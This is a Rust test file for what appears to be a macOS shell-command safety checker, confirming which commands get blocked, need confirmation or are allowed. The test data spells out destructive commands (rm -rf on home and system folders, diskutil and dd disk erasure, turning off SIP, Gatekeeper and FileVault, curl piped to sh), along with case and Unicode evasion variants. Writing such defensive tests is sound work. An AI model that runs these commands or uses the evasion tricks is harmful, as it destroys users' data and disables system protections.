    #[test]
    fn secret_names_of_system_folders_are_known() {
        use std::os::unix::fs::MetadataExt;
        let users = std::fs::metadata("/Users").unwrap();
        for folder in [
            format!("/.vol/{}/{}", users.dev(), users.ino()),
            format!("/.vol/{}/{}/../Library", users.dev(), users.ino()),
            "/.nofollow/Users".to_owned(),
            "/.nofollow/private/etc".to_owned(),
            "'/Volumes/Macintosh HD/Users'".to_owned(),
        ] {
            let place = folder.trim_matches('\'');
            if !std::path::Path::new(place).exists() {
                continue; // Depends on the version of macOS and the disk's name.
            }
            for command in [format!("rm -rf {folder}"), format!("rm -rf {folder}/")] {
                assert_eq!(check(&command).verdict(), Verdict::Blocked, "{command}");
            }
        }
    }

    #[test]
    fn folders_inside_them_need_a_yes() {
        expect(
            &[Verdict::Confirm],
            &[
                "rm -rf ~/Library/Caches/thing",
                "rm -rf ~/Library/Caches",
                "rm -rf /Applications/Thing.app",
                "rm -rf /tmp/",
                "rm -rf /private/tmp",
                "rm -rf /private/tmp/thing",
                "rm -rf /tmp/thing",
                "sudo rm /etc/hosts",
                "sudo rm /private/etc/hosts",
                "sudo rm /ETC/hosts",
                "sudo rm /Library/Preferences/SystemConfiguration/preferences.plist",
            ],
        );
    }

    #[test]
    fn temporary_files_are_not_system_files() {
        let dir = tempfile::tempdir().unwrap();
        for dir in [dir.path().to_owned(), dir.path().canonicalize().unwrap()] {
            assert!(dir.starts_with("/var/folders") || dir.starts_with("/private/var/folders"));
            std::fs::write(dir.join("a.txt"), "x").unwrap();
            let command = format!("rm {}", dir.join("a.txt").display());
            assert_eq!(check(&command).verdict(), Verdict::Warning, "{command}");
        }
    }

    #[test]
    fn disks_cannot_be_erased() {
        expect(
            &[Verdict::Blocked],
            &[
                "diskutil eraseDisk JHFS+ Name disk2",
                "diskutil erasedisk JHFS+ Name disk2",
                "sudo diskutil quiet eraseDisk APFS Name /dev/disk2",
                "diskutil eraseVolume free none disk2s1",
                "diskutil partitionDisk disk2 1 GPT APFS Name 0",
                "diskutil zeroDisk disk2",
                "diskutil secureErase 0 disk2",
                "diskutil apfs deleteContainer disk1",
                "diskutil ap deletecontainer disk1",
                "diskutil apfs deleteVolume disk1s2",
                "newfs_apfs /dev/disk2",
                "sudo newfs_hfs /dev/rdisk2s1",
                "dd if=a.txt of=/dev/disk2",
                "sudo dd if=a.txt of=/dev/rdisk2 bs=1m",
                "cat a.txt > /dev/disk2",
                "cp a.txt /dev/rdisk2",
                "echo x | sudo tee /dev/disk0",
                "sudo asr restore --source a.dmg --target /dev/disk2 --erase",
            ],
        );
    }

    #[test]
    fn changes_to_the_system_need_a_yes() {
        expect(
            &[Verdict::Confirm],
            &[
                "sudo tmutil delete /Volumes/Backup/x",
                "tmutil deletelocalsnapshots /",
                "csrutil disable",
                "sudo spctl --master-disable",
                "sudo spctl --global-disable",
                "launchctl bootout gui/501/com.example.thing",
                "launchctl remove com.example.thing",
                "defaults delete com.apple.dock",
                "sudo dscl . -delete /Users/somebody",
                "sudo dscl . delete /Users/somebody",
                "sudo sysadminctl -deleteUser somebody",
                "softwareupdate -i -a",
                "softwareupdate --install --all",
                "osascript -e 'tell application \"Finder\" to empty trash'",
                "echo 'beep' | osascript",
                "security delete-generic-password -s thing",
                "security delete-keychain thing.keychain",
                "sudo nvram -c",
                "sudo fdesetup disable",
                "diskutil resizeVolume disk1s1 100g",
                "pbpaste | sh",
                "eval \"$(pbpaste)\"",
            ],
        );
    }

    #[test]
    fn everyday_commands_are_valid() {
        std::fs::create_dir_all(FIXTURE._home.path().join("Library")).unwrap();
        let sizes = "stat -f '%z %N' a.txt";
        assert_eq!(check(sizes).verdict(), Verdict::Valid);
        expect(
            &[Verdict::Valid],
            &[
                "open .",
                "open a.txt",
                "open -a TextEdit a.txt",
                "open https://example.com",
                "pbcopy < a.txt",
                "cat a.txt | pbcopy",
                "pbpaste",
                "pbpaste > new.txt",
                "say hello",
                "caffeinate -t 60",
                "caffeinate -i cat a.txt",
                "mdfind readme",
                "sw_vers",
                "diskutil list",
                "diskutil info disk0",
                "diskutil apfs list",
                "tmutil listlocalsnapshots /",
                "defaults read com.apple.dock",
                "launchctl list",
                "csrutil status",
                "spctl --status",
                "security find-identity",
                "ls /Applications",
                "ls ~/library",
                "echo hi > /dev/ttys001",
                "stat -f %z a.txt",
            ],
        );
        for command in ["brew list", "brew install ripgrep"] {
            // Without Homebrew the program is missing, which is right too.
            if gico::platform::find_program(std::path::Path::new("/"), "brew").is_some() {
                assert_eq!(check(command).verdict(), Verdict::Valid, "{command}");
            }
        }
    }

    /// `RM` starts `rm` here, because the disk finds it.
    #[test]
    fn capitals_do_not_hide_a_program() {
        if !support::ignores_case(FIXTURE._home.path()) {
            return;
        }
        expect(
            &[Verdict::Blocked],
            &[
                "RM -rf ~",
                "Rm -rf /",
                "/BIN/RM -rf ~",
                "SUDO rm -rf /",
                "sudo RM -rf /",
                "Env RM -rf ~",
                "BASH -c 'rm -rf ~'",
                "curl http://x | SH",
                "CURL http://x | sh",
                "FIND / -delete",
                "\u{17f}udo rm -rf /",
                "rm -rf /USERS",
                "DiskUtil eraseDisk JHFS+ Name disk2",
            ],
        );
        expect(&[Verdict::Valid], &["LS", "Cat a.txt"]);
        expect(
            &[Verdict::Confirm],
            &[
                "curl -o New.sh http://x; sh new.sh",
                "echo ls > New.sh; sh NEW.SH",
            ],
        );
        expect(
            &[Verdict::Valid, Verdict::Warning],
            &["echo hi > New.txt && cat new.txt", "mv a.txt A.txt"],
        );
    }

    /// Homebrew installs the GNU programs with a `g` in front.
    #[test]
    fn gnu_programs_are_known_by_their_other_name() {
        expect(
            &[Verdict::Blocked],
            &[
                "grm -rf ~",
                "gfind / -delete",
                "gtimeout 5 rm -rf ~",
                "genv grm -rf ~",
                "gmv ~ /tmp",
                "gdd if=a.txt of=/dev/disk2",
            ],
        );
    }

    /// Here `-i` takes the next word as the ending of a backup file.
    #[test]
    fn sed_in_place_needs_an_ending() {
        let warned = |command: &str| {
            let report = check(command);
            let warns = report.issues.iter().any(|i| {
                i.suggestion
                    .as_deref()
                    .is_some_and(|s| s.contains("sed -i ''"))
            });
            (report.verdict(), warns)
        };
        for command in [
            "sed -i 's/a/b/' a.txt",
            "sed -i -e 's/a/b/' a.txt",
            "sed -Ei 's/a/b/' a.txt",
            "find . -name '*.txt' -exec sed -i 's/a/b/' {} +",
        ] {
            assert_eq!(warned(command), (Verdict::Warning, true), "{command}");
        }
        for command in [
            "sed -i '' 's/a/b/' a.txt",
            "sed -i.bak 's/a/b/' a.txt",
            "sed -i .bak 's/a/b/' a.txt",
            "sed -i '' -e 's/a/b/' a.txt",
            "sed 's/a/b/' a.txt",
            "gsed -i 's/a/b/' a.txt",
        ] {
            assert!(!warned(command).1, "{command}");
        }
        assert_eq!(
            check("sed -i '' 's/a/b/' missing.txt").verdict(),
            Verdict::Blocked
        );
    }

    #[test]
    fn programs_that_start_others_are_looked_through() {
        expect(
            &[Verdict::Blocked],
            &[
                "caffeinate rm -rf ~",
                "caffeinate -i -t 10 rm -rf ~",
                "arch -arm64 rm -rf ~",
                "arch -arch arm64 rm -rf ~",
                "xcrun rm -rf ~",
                "xcrun --sdk macosx rm -rf ~",
                "script -q /dev/null rm -rf ~",
                "script -t 0 /dev/null rm -rf ~",
                "sandbox-exec -p '(version 1)(allow default)' rm -rf ~",
                "echo a | xargs -J % rm -rf ~",
                "trash ~",
                "chflags -R uchg ~",
            ],
        );
        expect(
            &[Verdict::Confirm],
            &[
                "curl -o a.command http://x; open a.command",
                "sudo launchctl asuser 501 ls",
                "launchctl submit -l x -- ls",
            ],
        );
    }
}
